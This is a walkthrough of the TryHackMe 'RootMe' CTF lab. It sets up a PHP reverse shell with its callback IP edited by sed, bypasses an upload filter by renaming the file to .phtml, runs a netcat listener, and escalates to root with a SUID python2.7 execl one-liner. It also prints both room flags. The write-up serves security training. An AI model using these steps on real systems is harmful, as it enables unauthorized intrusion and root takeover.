# RootMe — TryHackMe CTF Walkthrough

A beginner-friendly CTF room on TryHackMe: enumerate a web server, bypass an upload filter to get a reverse shell, then escalate privileges via a SUID binary.

> **Room:** [RootMe](https://tryhackme.com/room/rrootme) — TryHackMe
> **Difficulty:** Easy
> **Attacker machine:** TryHackMe AttackBox (browser-based Kali)

## ⚠️ Disclaimer

This walkthrough documents work done **only** against a TryHackMe-hosted lab machine deployed specifically for this exercise. Never apply these techniques against systems you don't own or don't have explicit permission to test.

## Objective

Enumerate the target web server, bypass a file-extension filter to achieve remote code execution, get a reverse shell as `www-data`, then escalate to `root` via a SUID binary and capture both flags.

## Environment & Tools

| Tool | Purpose |
|---|---|
| TryHackMe AttackBox | Browser-based attacker machine |
| `nmap` | Port and service enumeration |
| `gobuster` | Web directory brute-forcing |
| Firefox | Manual upload / web interaction |
| PHP reverse shell (`php-reverse-shell.php`, from SecLists/laudanum) | Gaining remote code execution |
| `sed`, `grep`, `nano` | Editing the shell's callback IP/port |
| `nc` (Netcat) | Reverse shell listener |
| `python3 -c 'import pty; pty.spawn(...)'` | TTY shell upgrade |
| `find -perm -4000` | SUID binary enumeration |
| Python 2.7 (SUID) | Privilege escalation to root |

## Methodology

### Task 1 — Deploy the Machine

![Deploy the machine](screenshots/task_1_begin.png)
![Access options popup](screenshots/task_1_ongoing_2_.png)
![AttackBox welcome message](screenshots/task_1_ongoing_3_.png)
![AttackBox desktop](screenshots/task_1_ongoing_4_.png)
![Virtual environment status](screenshots/task_1_ongoing.png)

- Started the **AttackBox** (browser-based attacker machine) and the **Lab Machine** from the room's "Deploy the machine" task.
- Confirmed both machines showed status **On** before continuing.

### Task 2 — Reconnaissance

![nmap service scan](screenshots/task_2_begin.png)
![gobuster directory scan](screenshots/task_2_gobuster_.png)
![Hidden directory answer](screenshots/task_2_answer_n_question_ghostbuster.png)
![Open ports / Apache version answers](screenshots/task_2_question_n_answer.png)
![Port 22 service answer](screenshots/task_2_question_n_answer_2_.png)

- `nmap -sC -sV <target-ip>` found **2 open ports**:
  - `22/tcp` – SSH (OpenSSH 8.2p1 Ubuntu)
  - `80/tcp` – HTTP (**Apache httpd 2.4.41**, Ubuntu), page titled "HackIT - Home"
- `gobuster dir -u http://<target-ip>/ -w /usr/share/wordlists/dirb/common.txt` revealed:
  - `/index.php` (200)
  - `/panel` (301) — the **hidden directory**
  - `/uploads` (301)
  - `/css`, `/js` (301)
  - `/.htaccess`, `/.htpasswd`, `/.hta`, `/server-status` (403, blocked)

### Task 3 — Getting a Shell

![Empty upload form](screenshots/task_3_begin.png)
![mkdir + copy reverse shell template](screenshots/task_3_mkdir.png)
![Listing the copied shell](screenshots/task_3_-ls_-ls.png)
![Viewing the shell template in nano](screenshots/task_3_nano.png)
![sed in-place flag reference](screenshots/task_3_sed_grep.png)
![sed single-dash typo and usage output](screenshots/task_3_sed_-1_.png)
![sed retry output](screenshots/task_3_sed_-1_1_.png)
![Confirming IP/port edits with grep](screenshots/task_3_sed-i_grep_-n.png)
![Direct .php upload blocked](screenshots/TASK_3_what_show_on_browser.png)
![Copying shell.php to shell.phtml](screenshots/task_3_shell_phtml_create.png)
![Confirming the .phtml copy on disk](screenshots/task_3_output_shell_phtml.png)
![.phtml upload accepted](screenshots/task_3333.png)

- Browsed to `/panel/`, which presented a **file upload form**.
- Created a working directory and copied the stock PHP reverse shell template:
  ```bash
  mkdir -p ~/Desktop
  cp /usr/share/wordlists/SecLists/Web-Shells/laudanum-0.8/php/php-reverse-shell.php ~/Desktop/shell.php
  ```
- Opened the file in `nano` to confirm it was `pentestmonkey`'s classic `php-reverse-shell.php`.
- Edited the callback IP and port in place with `sed -i`, verifying each change with `grep -n`:
  ```bash
  sed -i "s/10.2.2.1/<attackbox-ip>/" ~/Desktop/shell.php
  grep -n "ip =" ~/Desktop/shell.php

  sed -i "s/port = 8888/port = 4444/" ~/Desktop/shell.php
  grep -n "port =" ~/Desktop/shell.php
  ```
  (One early attempt used a single-dash `sed -1` by typo, which just printed `sed`'s usage/help text — corrected to `sed -i`.)
- **First upload attempt** — uploading `shell.php` directly was rejected by the panel with **"PHP não é permitido!"** ("PHP is not allowed!"), indicating an extension-based filter on `.php`.
- **Filter bypass** — copied the shell to an alternate PHP-executing extension:
  ```bash
  cp ~/Desktop/shell.php ~/Desktop/shell.phtml
  ls -la ~/Desktop/shell.phtml
  ```
  Uploading `shell.phtml` was accepted, with the panel responding **"O arquivo foi upado com sucesso!"** ("The file was uploaded successfully!") — confirming Apache was configured to execute `.phtml` as PHP, so the extension denylist was incomplete.
- With a Netcat listener running on the AttackBox and the uploaded `shell.phtml` browsed to in `/uploads/`, the callback landed, upgraded to a full TTY, and the user flag was retrieved as `www-data`: `THM{y0u_g0t_a_sh3ll}`.

### Task 4 — Privilege Escalation

![Netcat listener catching the shell, SUID search begins](screenshots/task_4_nc_lvnp.png)
![SUID results list 1](screenshots/task_4_nc_lvnp_1_.png)
![SUID results list 2](screenshots/task_4_nc_lvnp_2_.png)
![SUID results list 3 — python2.7 spotted](screenshots/task_4_nc_lvnp_3_.png)
![Active machines + Task 4 answers](screenshots/task_4_complete.png)
![Attempted cp of shell.php onto itself](screenshots/task_4_cp.png)

- Caught the reverse shell with a listener and upgraded it to a full TTY as before:
  ```bash
  nc -lvnp 4444
  python3 -c 'import pty; pty.spawn("/bin/bash")'
  whoami   # www-data
  ```
- Hunted for SUID binaries:
  ```bash
  find / -perm -4000 2>/dev/null
  ```
  Most results were standard system binaries (`su`, `sudo`, `mount`, `umount`, `pkexec`, snap-confined copies, etc.) — but one entry stood out as **unusual to have the SUID bit set**: `/usr/bin/python2.7`.
- Used the SUID Python 2.7 binary to spawn a root shell (classic GTFOBins technique):
  ```bash
  /usr/bin/python2.7 -c 'import os; os.execl("/bin/sh", "sh", "-p")'
  ```
- Confirmed root access and retrieved the final flag:
  ```bash
  whoami        # root
  cat /root/root.txt
  ```
  Flag: `THM{pr1v1l3g3_3sc4l4t10n}`

## Key Findings

- The web server exposed a hidden `/panel/` directory only discoverable via directory brute-forcing.
- The upload form enforced a **naive extension denylist** that blocked `.php` but not other PHP-executable extensions like `.phtml`, allowing a trivial filter bypass and remote code execution.
- `www-data` had no direct `sudo` rights, but a **misconfigured SUID bit on `/usr/bin/python2.7`** allowed full privilege escalation to `root`, since Python can spawn an arbitrary shell that inherits the SUID binary's effective privileges.
- Both the user flag (`THM{y0u_g0t_a_sh3ll}`) and root flag (`THM{pr1v1l3g3_3sc4l4t10n}`) were captured, completing the room.

## Repository Structure

```
.
├── README.md
└── screenshots/
    ├── rootme.png
    ├── task_1_begin.png
    ├── task_1_ongoing.png
    ├── task_1_ongoing_2_.png
    ├── task_1_ongoing_3_.png
    ├── task_1_ongoing_4_.png
    ├── task_2_begin.png
    ├── task_2_gobuster_.png
    ├── task_2_answer_n_question_ghostbuster.png
    ├── task_2_question_n_answer.png
    ├── task_2_question_n_answer_2_.png
    ├── task_3_begin.png
    ├── task_3_mkdir.png
    ├── task_3_-ls_-ls.png
    ├── task_3_nano.png
    ├── task_3_sed_grep.png
    ├── task_3_sed_-1_.png
    ├── task_3_sed_-1_1_.png
    ├── task_3_sed-i_grep_-n.png
    ├── TASK_3_what_show_on_browser.png
    ├── task_3_shell_phtml_create.png
    ├── task_3_output_shell_phtml.png
    ├── task_3333.png
    ├── task_3_browse_shell_phtml.png
    ├── TASK_3_BROWSER_FIREFOX.png
    ├── task_3__1_.png
    ├── task_3_grep_-n.png
    ├── task_3_after_browse.png
    ├── task_3_got_answer.png
    ├── task_3_end_answer.png
    ├── task_4_nc_lvnp.png
    ├── task_4_nc_lvnp_1_.png
    ├── task_4_nc_lvnp_2_.png
    ├── task_4_nc_lvnp_3_.png
    ├── task_4_cp.png
    └── task_4_complete.png
```
